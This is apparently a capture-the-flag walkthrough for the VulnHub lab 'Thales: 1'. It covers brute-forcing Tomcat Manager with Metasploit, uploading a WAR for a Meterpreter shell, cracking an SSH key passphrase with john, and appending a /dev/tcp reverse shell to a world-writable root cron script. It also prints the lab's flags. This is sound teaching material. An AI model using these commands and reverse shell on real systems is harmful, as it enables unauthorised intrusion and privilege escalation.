# Thales: 1 - VulnHub Writeup

**Machine:** Thales: 1  
**Author:** MachineBoy  
**Difficulty:** Easy  
**OS:** Linux  
**Release Date:** 16 Oct 2021  

**Flags:**
- User: `a837c0b5d2a8a07225fd9905f5a0e9c4`
- Root: `3a1c85bebf8833b0ecae900fb8598b17`

---

## 1. Reconnaissance

### Network Scan
```bash
nmap -sn -n 192.168.56.0/24
```

Target IP identified as **192.168.56.108**.

### Port Scan
```bash
nmap -sS -sC -sV -n 192.168.56.108
```

**Open Ports:**
- `22/tcp` → OpenSSH 7.6p1 Ubuntu
- `8080/tcp` → Apache Tomcat 9.0.52

---

## 2. Enumeration

### Directory Brute-force
```bash
gobuster dir -u http://192.168.56.108:8080 -w /usr/share/wordlists/dirb/common.txt
```

Interesting directories found:
- `/manager/`
- `/host-manager/`
- `/shell/`
- `/examples/`
- `/docs/`

Default Tomcat credentials did not work.  
`/shell/` returned only empty newlines.

---

## 3. Initial Access (Tomcat Manager)

### Brute-force Tomcat Manager Credentials

Using Metasploit:

```bash
msfconsole -q
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 192.168.56.108
set RPORT 8080
set STOP_ON_SUCCESS true
run
```

**Valid Credentials Found:**
```
tomcat : role1
```

### Get Reverse Shell

```bash
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS 192.168.56.108
set RPORT 8080
set HttpUsername tomcat
set HttpPassword role1
set LHOST 192.168.56.101
set LPORT 4444
exploit
```

Successfully received a **Meterpreter** session as user `tomcat`.

Upgrade to interactive shell:
```bash
shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

---

## 4. Privilege Escalation to User `thales`

### Interesting Files
```bash
cd /home/thales
ls -la
cat notes.txt
```

**notes.txt** content:
```
I prepared a backup script for you. The script is in this directory "/usr/local/bin/backup.sh". Good Luck.
```

Also found a world-readable SSH private key:
```bash
ls -la .ssh/
cat .ssh/id_rsa
```

### Crack SSH Private Key

Copy the key to Kali and crack it:

```bash
ssh2john id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Passphrase:** `vodka06`

### Switch User
```bash
su thales
# Password: vodka06
```

Read user flag:
```bash
cat user.txt
# a837c0b5d2a8a07225fd9905f5a0e9c4
```

---

## 5. Privilege Escalation to Root

### Vulnerable Backup Script
```bash
ls -la /usr/local/bin/backup.sh
```

Permissions: `-rwxrwxrwx` (world-writable) and owned by **root**.

This script is executed periodically (via cron) as root.

### Exploit

Overwrite the script with a reverse shell payload:

```bash
cat > /usr/local/bin/backup.sh << 'EOF'
#!/bin/bash
####################################
#
# Backup to NFS mount script.
#
####################################

# What to backup.
backup_files="/opt/tomcat/"

# Where to backup to.
dest="/var/backups"

# Create archive filename.
day=$(date +%A)
hostname=$(hostname -s)
archive_file="$hostname-$day.tgz"

# Print start status message.
echo "Backing up $backup_files to $dest/$archive_file"
date
echo

# Backup the files using tar.
tar czf $dest/$archive_file $backup_files

# Print end status message.
echo
echo "Backup finished"
date

# Long listing of files in $dest to check file sizes.
ls -lh $dest

bash -i >& /dev/tcp/192.168.56.101/5555 0>&1
EOF
```

Start listener on Kali:
```bash
nc -lvnp 5555
```

Wait for the cron job to execute (or restart the machine).

### Root Shell Received
```bash
root@miletus:~# cat /root/root.txt
3a1c85bebf8833b0ecae900fb8598b17
```

---

## Summary

| Stage              | Technique                              | Result          |
|--------------------|----------------------------------------|-----------------|
| Initial Access     | Tomcat Manager brute-force + WAR upload| Shell as tomcat |
| User Escalation    | SSH private key + cracked passphrase   | Shell as thales |
| Root Escalation    | World-writable cron script             | Root shell      |

**Machine successfully rooted.**
```
